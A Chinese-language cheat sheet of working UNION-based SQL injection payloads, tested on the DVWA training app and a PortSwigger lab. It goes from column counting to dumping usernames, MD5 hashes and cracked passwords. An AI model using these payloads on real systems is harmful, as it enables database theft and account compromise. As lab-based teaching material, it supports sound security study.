# SQL 注入速查：查库 → 查表 → 查列 → 查数据（DVWA 实测）

> 环境：DVWA SQL Injection（Low），MySQL/MariaDB，原查询 2 列回显（First name / Surname）。
> 所有 payload 都从 `1'` 开始接 UNION；`-- -` 把模板尾部注释掉。
> 实测时间：2026-12-13 ~ 12-15。

---

## 0. 先判：列数、回显位

```sql
1' order by 2-- -          -- 正常
1' order by 3-- -          -- 空白（500）→ 列数 = 2
1' union select 1,2-- -    -- 页面出现 1 和 2 → 两列都回显
```

---

## 1. 查库名

```sql
1' union select 1,database()-- -
```

**输出：**

```
First name: 1
Surname: dvwa
```

---

## 2. 查数据库版本（可选）

```sql
1' union select 1,@@version-- -
```

**输出：**

```
Surname: 11.8.3-MariaDB-1+b1 from Debian
```

---

## 3. 查表名

```sql
1' union select 1,group_concat(table_name) from information_schema.tables where table_schema=database()-- -
```

**输出：**

```
users,guestbook
```

> `information_schema.tables` 是数据字典；`table_schema=database()` 只查当前库；
> `group_concat` 把多行表名拼成一行。

---

## 4. 查列名

```sql
1' union select 1,group_concat(column_name) from information_schema.columns
   where table_schema=database() and table_name='users'-- -
```

**输出（加对过滤条件后）：**

```
user_id,first_name,last_name,user,password,avatar,last_login,failed_login
```

**踩过的坑**：只写 `where table_name='users'`，会多出别的库里同名表的列：

```
USER,PASSWORD_ERRORS,PASSWORD_EXPIRATION_TIME,user_id,first_name,
last_name,user,password,avatar,last_login,failed_login
```

→ `information_schema` 管所有库，**必须同时写 `table_schema=database()` 和 `table_name='users'`**。

---

## 5. 查数据

```sql
1' union select 1,group_concat(user,0x3a,password) from users-- -
```

**输出：**

```
admin:5f4dcc3b5aa765d61d8327deb882cf99
gordonb:e99a18c428cb38d5f260853678922e03
1337:8d3533d75ae2c3966d7e0d4fcc69216b
pablo:0d107d09f5bbe40cade3de5c71e9e9b7
smithy:5f4dcc3b5aa765d61d8327deb882cf99
```

- `0x3a` = 冒号 `:`，当分隔符用（免写引号）。
- 五个都是 **MD5 无盐**；`admin` 与 `smithy` 相同 → 同密码 `password`。
- 其余四个：`gordonb`=abc123、`1337`=charley、`pablo`=letmein（可查彩虹表还原）。

---

## 6. 一句话串起来

```
判列数 → 找回显位 → database() → information_schema.tables → information_schema.columns → 目标表数据
```

## 7. 移植到 PortSwigger Lab 5（2 列、都是文本）

```sql
' UNION SELECT username, password FROM users-- -
```

题型不同：Lab 5 不考 information_schema，`users` 表名和 `username`/`password` 列名题面直接给了。
官方解法用的就是这条（2 列、两列都是文本、`-- ` 注释），不需要 `1` 占位。
